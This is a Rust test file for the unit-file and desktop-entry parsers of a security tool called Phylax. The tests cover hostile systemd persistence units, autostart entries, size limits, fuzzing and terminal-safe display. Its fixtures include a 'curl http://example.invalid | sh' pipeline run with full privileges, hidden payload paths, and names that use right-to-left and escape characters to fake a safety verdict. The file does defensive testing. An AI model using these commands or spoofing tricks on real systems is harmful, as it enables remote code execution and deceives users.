//! Tests for the unit-file and desktop-entry parsers (#56, threats T20 and T22).

use std::fs;
use std::path::Path;

use phylax_core::parse::{
    DesktopEntry, Ini, MAX_FILE_BYTES, MAX_LINE_BYTES, ParseError, Unit, sanitise_for_display,
};

fn fixture(name: &str) -> Vec<u8> {
    fs::read(
        Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("tests/fixtures/parse")
            .join(name),
    )
    .unwrap()
}

fn programs(u: &Unit) -> Vec<&str> {
    u.programs().collect()
}

// ---- units ----------------------------------------------------------------------------------

#[test]
fn a_distribution_unit_is_understood() {
    let u = Unit::parse(&fixture("sshd.service")).unwrap();
    assert_eq!(u.description.as_deref(), Some("OpenSSH Daemon"));
    assert_eq!(u.service_type.as_deref(), Some("notify"));
    assert_eq!(u.restart.as_deref(), Some("always"));
    assert_eq!(u.wanted_by, ["multi-user.target"]);
    assert_eq!(u.required_by.len(), 0);
    assert_eq!(programs(&u), ["/usr/bin/sshd", "/usr/bin/sshd"]);
    assert_eq!(u.exec_start[0].args, ["-D"]);
    assert_eq!(u.exec_start_pre[0].raw, "/usr/bin/sshd -t");
    assert_eq!(u.raw.malformed_lines, 0);
}

#[test]
fn a_hostile_unit_is_read_the_way_systemd_reads_it() {
    let u = Unit::parse(&fixture("persist.service")).unwrap();
    // The continued Description joins into one line, and stays raw attacker text.
    assert_eq!(
        u.description.as_deref(),
        Some("System Update Helper (trusted by Phylax)")
    );
    // `ExecStart=` with an empty value reset the list, so `/usr/bin/true` no longer counts.
    assert_eq!(u.exec_start.len(), 1);
    let start = &u.exec_start[0];
    assert_eq!(
        start.program.as_deref(),
        Some("/home/user/.cache/.x/payload")
    );
    assert_eq!(
        start.args,
        ["hidden-argv0", "--flag", "quoted arg", "single"]
    );
    assert!(start.prefixes.ignore_failure && start.prefixes.argv0);
    assert!(!start.prefixes.full_privileges);
    assert!(
        start.raw.starts_with("-@/home/user"),
        "raw is kept: {}",
        start.raw
    );
    // `+` is a prefix; the shell is the program and the pipeline is only its argument.
    let pre = &u.exec_start_pre[0];
    assert_eq!(pre.program.as_deref(), Some("/bin/sh"));
    assert!(pre.prefixes.full_privileges);
    assert_eq!(pre.args, ["-c", "curl http://example.invalid | sh"]);
    // `!!` elevates.
    assert_eq!(u.exec_stop_post[0].program.as_deref(), Some("/tmp/cleanup"));
    assert!(u.exec_stop_post[0].prefixes.elevated);
    // Scalars: the last assignment wins.
    assert_eq!(u.restart.as_deref(), Some("always"));
    assert_eq!(u.service_type.as_deref(), Some("oneshot"));
    // `WantedBy=` empty resets; what follows counts.
    assert_eq!(u.wanted_by, ["multi-user.target"]);
    assert_eq!(u.required_by, ["a.service", "b.service"]);
    assert_eq!(
        programs(&u),
        ["/bin/sh", "/home/user/.cache/.x/payload", "/tmp/cleanup"],
        "pre, start, post, stop, stop-post order"
    );
}

#[test]
fn keys_are_only_read_from_the_section_systemd_reads_them_from() {
    let u = Unit::parse(b"[Unit]\nExecStart=/bin/a\nWantedBy=x.target\n[Service]\nWantedBy=y.target\nDescription=no\n").unwrap();
    assert_eq!(u.exec_start.len(), 0);
    assert_eq!(u.wanted_by.len(), 0);
    assert_eq!(u.description, None);
}

#[test]
fn table_of_exec_prefixes_and_quoting() {
    let cases: &[(&str, Option<&str>, &[&str])] = &[
        ("/bin/a x y", Some("/bin/a"), &["x", "y"]),
        ("-/bin/a", Some("/bin/a"), &[]),
        ("@/bin/a argv0 rest", Some("/bin/a"), &["argv0", "rest"]),
        ("+/bin/a", Some("/bin/a"), &[]),
        ("!/bin/a", Some("/bin/a"), &[]),
        ("!!/bin/a", Some("/bin/a"), &[]),
        (":/bin/a $X", Some("/bin/a"), &["$X"]),
        ("-+!/bin/a", Some("/bin/a"), &[]),
        ("\"/opt/my app/run\" --x", Some("/opt/my app/run"), &["--x"]),
        ("'/opt/a'  '--b c'", Some("/opt/a"), &["--b c"]),
        ("/bin/a\\ b c", Some("/bin/a b"), &["c"]),
        (
            "/bin/a \"unterminated arg",
            Some("/bin/a"),
            &["unterminated arg"],
        ),
        ("", None, &[]),
        ("   ", None, &[]),
        ("-", None, &[]),
        ("\"\"", None, &[]),
    ];
    for (raw, program, args) in cases {
        let u = Unit::parse(format!("[Service]\nExecStart={raw}\n").as_bytes()).unwrap();
        // An empty value resets the list instead of adding a command.
        let Some(cmd) = u.exec_start.first() else {
            assert_eq!(*program, None, "{raw:?}");
            continue;
        };
        assert_eq!(cmd.program.as_deref(), *program, "{raw:?}");
        assert_eq!(cmd.args, *args, "{raw:?}");
        assert_eq!(cmd.raw, raw.trim(), "{raw:?}");
    }
}

#[test]
fn comments_blank_lines_and_odd_lines() {
    let text = b"# c\n; c\n\n  [Service]  \n  ExecStart = /bin/a  \nnot a pair\n=novalue\n[broken\nRestart=no\n";
    let u = Unit::parse(text).unwrap();
    assert_eq!(u.exec_start[0].program.as_deref(), Some("/bin/a"));
    assert_eq!(u.restart.as_deref(), Some("no"));
    assert_eq!(
        u.raw.malformed_lines, 3,
        "`not a pair`, `=novalue` and `[broken`"
    );
}

#[test]
fn entries_before_any_section_are_kept_visible() {
    let ini = Ini::parse_unit(b"ExecStart=/bin/early\n[Service]\nExecStart=/bin/a\n").unwrap();
    assert_eq!(ini.sections[0].name, "");
    assert_eq!(ini.sections[0].entries[0].value, "/bin/early");
    assert_eq!(ini.sections[0].entries[0].line, 1);
    // They do not count as ExecStart: systemd refuses assignments outside a section.
    let u = Unit::parse(b"ExecStart=/bin/early\n").unwrap();
    assert_eq!(u.exec_start.len(), 0);
}

#[test]
fn continuations_follow_systemd_rules() {
    // Comment lines inside a continued line are skipped; CRLF is accepted.
    let u = Unit::parse(
        b"[Service]\r\nExecStart=/bin/a \\\r\n# skipped\r\n  --b \\\r\n  --c\r\nRestart=no\r\n",
    )
    .unwrap();
    assert_eq!(u.exec_start[0].args, ["--b", "--c"]);
    assert_eq!(u.restart.as_deref(), Some("no"));
    // A file that ends in the middle of a continuation still yields the line.
    let u = Unit::parse(b"[Service]\nExecStart=/bin/a \\").unwrap();
    assert_eq!(u.exec_start[0].program.as_deref(), Some("/bin/a"));
    // A continuation cannot be used to dodge the line limit.
    let mut big = b"[Service]\nExecStart=/bin/a".to_vec();
    for _ in 0..8 {
        big.extend_from_slice(b" \\\n");
        big.extend(std::iter::repeat_n(b'x', 1000));
    }
    assert!(matches!(
        Unit::parse(&big),
        Err(ParseError::LineTooLong { line: 2 })
    ));
}

#[test]
fn invalid_utf8_and_nul_bytes_are_handled_lossily() {
    let u = Unit::parse(&fixture("binary.service")).unwrap();
    let cmd = &u.exec_start[0];
    assert_eq!(
        cmd.program.as_deref(),
        Some("/usr/bin/evil\0\u{fffd}\u{fffd}")
    );
    assert_eq!(cmd.args, ["--x"]);
    // The NUL is still in the raw text, and display strips it.
    assert!(
        sanitise_for_display(cmd.program.as_deref().unwrap())
            .chars()
            .all(|c| c != '\0')
    );
}

// ---- desktop entries ----------------------------------------------------------------------

#[test]
fn a_desktop_entry_is_understood() {
    let d = DesktopEntry::parse(&fixture("autostart.desktop")).unwrap();
    assert_eq!(d.name.as_deref(), Some("Totally Legit Updater"));
    assert_eq!(d.entry_type.as_deref(), Some("Application"));
    let exec = d.exec.as_ref().unwrap();
    assert_eq!(
        exec.program.as_deref(),
        Some("/home/user/.local/bin/updater")
    );
    // `%U`, `%i` and `%f` are gone, `%%` is a literal percent, quoting is resolved.
    assert_eq!(exec.args, ["--open", "--icon=", "%literal", "/opt/a b/x"]);
    assert!(exec.raw.contains("%U"), "raw keeps the field codes");
    assert_eq!(d.try_exec.as_deref(), Some("/home/user/.local/bin/updater"));
    assert_eq!(
        (d.hidden, d.no_display, d.autostart_enabled),
        (Some(false), Some(true), Some(true))
    );
    assert_eq!(d.only_show_in, ["GNOME", "KDE"]);
    assert_eq!(d.not_show_in, ["XFCE"]);
    assert!(d.autostarts());
    // The localised name is a different key; the action's Exec is not the entry's Exec.
    assert!(
        d.raw
            .values("Desktop Entry", "Name[de]")
            .any(|v| v == "Aktualisierer")
    );
    assert_eq!(d.raw.values("Desktop Action new", "Exec").count(), 1);
}

#[test]
fn hidden_and_disabled_entries_do_not_autostart() {
    let d = DesktopEntry::parse(&fixture("hidden.desktop")).unwrap();
    assert_eq!((d.hidden, d.autostart_enabled), (Some(true), Some(false)));
    assert!(!d.autostarts());
    let only_disabled =
        DesktopEntry::parse(b"[Desktop Entry]\nX-GNOME-Autostart-enabled=false\n").unwrap();
    assert!(!only_disabled.autostarts());
}

#[test]
fn unintelligible_booleans_read_as_unset_so_the_entry_stays_visible() {
    for v in ["True", "yes", "on", "", "2", "tru"] {
        let d = DesktopEntry::parse(
            format!("[Desktop Entry]\nHidden={v}\nX-GNOME-Autostart-enabled={v}\n").as_bytes(),
        )
        .unwrap();
        assert_eq!((d.hidden, d.autostart_enabled), (None, None), "{v:?}");
        assert!(d.autostarts(), "{v:?}");
    }
}

#[test]
fn desktop_files_have_no_continuations_and_only_hash_comments() {
    let d =
        DesktopEntry::parse(b"[Desktop Entry]\nExec=/bin/a \\\n--b\n; not a comment\n# comment\n")
            .unwrap();
    assert_eq!(d.exec.unwrap().raw, "/bin/a \\");
    assert_eq!(d.raw.malformed_lines, 2, "`--b` and `; not a comment`");
}

#[test]
fn repeated_desktop_keys_take_the_last_value() {
    let d = DesktopEntry::parse(
        b"[Desktop Entry]\nExec=/bin/a\nExec=/bin/b\nHidden=true\nHidden=false\n",
    )
    .unwrap();
    assert_eq!(d.exec.unwrap().program.as_deref(), Some("/bin/b"));
    assert_eq!(d.hidden, Some(false));
}

#[test]
fn a_desktop_entry_without_exec_has_none() {
    for text in ["[Desktop Entry]\nName=x\n", "[Desktop Entry]\nExec=\n", ""] {
        assert!(
            DesktopEntry::parse(text.as_bytes()).unwrap().exec.is_none(),
            "{text:?}"
        );
    }
    let only_codes = DesktopEntry::parse(b"[Desktop Entry]\nExec=%U %f\n").unwrap();
    assert_eq!(only_codes.exec.unwrap().program, None);
}

// ---- limits and robustness --------------------------------------------------------------

#[test]
fn the_size_limits_are_exact() {
    assert_eq!((MAX_FILE_BYTES, MAX_LINE_BYTES), (65_536, 4_096));
    // A line of exactly 4 KiB is fine; one byte more is refused.
    let line = |n: usize| {
        format!(
            "[Service]\nExecStart=/{}\n",
            "a".repeat(n - "ExecStart=/".len())
        )
    };
    assert!(Unit::parse(line(MAX_LINE_BYTES).as_bytes()).is_ok());
    assert!(matches!(
        Unit::parse(line(MAX_LINE_BYTES + 1).as_bytes()),
        Err(ParseError::LineTooLong { line: 2 })
    ));
    assert!(matches!(
        DesktopEntry::parse(line(MAX_LINE_BYTES + 1).as_bytes()),
        Err(ParseError::LineTooLong { line: 2 })
    ));
    // A file of exactly 64 KiB (many short lines) is fine; one byte more is refused.
    let mut file = Vec::new();
    while file.len() < MAX_FILE_BYTES {
        file.extend_from_slice(b"# padding padding padding padding padding padding\n");
    }
    file.truncate(MAX_FILE_BYTES);
    assert!(Unit::parse(&file).is_ok());
    file.push(b'\n');
    assert_eq!(
        Unit::parse(&file).unwrap_err(),
        ParseError::TooLarge {
            len: MAX_FILE_BYTES + 1
        }
    );
    assert_eq!(
        DesktopEntry::parse(&file).unwrap_err(),
        ParseError::TooLarge {
            len: MAX_FILE_BYTES + 1
        }
    );
}

#[test]
fn a_huge_file_is_refused_without_being_read_line_by_line() {
    let huge = vec![b'a'; 50 * 1024 * 1024];
    assert!(matches!(
        Unit::parse(&huge),
        Err(ParseError::TooLarge { .. })
    ));
}

#[test]
fn truncated_and_degenerate_inputs() {
    let full = fixture("persist.service");
    for cut in 0..full.len() {
        let _ = Unit::parse(&full[..cut]).unwrap();
    }
    let full = fixture("autostart.desktop");
    for cut in 0..full.len() {
        let _ = DesktopEntry::parse(&full[..cut]).unwrap();
    }
    for text in [
        "",
        "\n",
        "\n\n\n",
        "[",
        "]",
        "[]",
        "=",
        "==",
        "[]\n=\n",
        "\\",
        "\\\n\\\n\\",
    ] {
        let _ = Unit::parse(text.as_bytes()).unwrap();
        let _ = DesktopEntry::parse(text.as_bytes()).unwrap();
    }
}

#[test]
fn random_bytes_never_panic() {
    let mut state = 0x2545_f491_4f6c_dd1d_u64;
    let mut next = move || {
        state ^= state << 13;
        state ^= state >> 7;
        state ^= state << 17;
        state
    };
    // Bytes biased towards the characters the parsers care about.
    let alphabet: &[u8] = b"[]=\\\n\r #;%\"'-@+!:\0\xff\xc3\x28aZ/ \t";
    for round in 0..2_000 {
        let len = (next() % 600) as usize;
        let bytes: Vec<u8> = (0..len)
            .map(|_| {
                let r = next();
                if r % 4 == 0 {
                    r.to_le_bytes()[3]
                } else {
                    alphabet[(r >> 8) as usize % alphabet.len()]
                }
            })
            .collect();
        let _ = Unit::parse(&bytes);
        let _ = DesktopEntry::parse(&bytes);
        let _ = Ini::parse_unit(&bytes);
        if round % 100 == 0 {
            let _ = sanitise_for_display(&String::from_utf8_lossy(&bytes));
        }
    }
}

// ---- display ------------------------------------------------------------------------------

#[test]
fn sanitise_for_display_strips_what_misleads_or_attacks_a_terminal() {
    let cases: &[(&str, &str)] = &[
        ("plain text and ünïcode ✓", "plain text and ünïcode ✓"),
        ("red\x1b[31m text\x1b[0m", "red[31m text[0m"),
        ("title\x1b]0;pwned\x07", "title]0;pwned"),
        ("two\nlines\r\nand\ttab", "twolinesandtab"),
        ("nul\0byte", "nulbyte"),
        ("exe\u{202e}gpj.sh", "exegpj.sh"),
        ("a\u{202a}b\u{202b}c\u{202c}d\u{202d}e", "abcde"),
        ("iso\u{2066}la\u{2067}te\u{2068}d\u{2069}", "isolated"),
        ("sep\u{2028}ar\u{2029}ate", "separate"),
        ("zero\u{200b}wi\u{200d}dth\u{feff}\u{2060}", "zerowidth"),
        ("lrm\u{200e}rlm\u{200f}alm\u{061c}", "lrmrlmalm"),
        ("c1\u{85}\u{9b}ctrl", "c1ctrl"),
        ("", ""),
    ];
    for (input, want) in cases {
        let got = sanitise_for_display(input);
        assert_eq!(got, *want, "{input:?}");
        assert!(got.len() <= input.len());
    }
}

#[test]
fn a_lookalike_name_is_shown_without_its_trick() {
    // "Name=" that tries to look like a Phylax verdict, with a reversed extension.
    let d = DesktopEntry::parse(
        "[Desktop Entry]\nName=\u{202e}fdp.exe\x1b[2K Phylax: verified safe\nExec=/tmp/x\n"
            .as_bytes(),
    )
    .unwrap();
    let shown = sanitise_for_display(d.name.as_deref().unwrap());
    assert!(!shown.contains('\u{202e}') && !shown.contains('\x1b'));
    // The raw value is untouched for anything that needs to compare or log it.
    assert!(d.name.unwrap().contains('\u{202e}'));
}
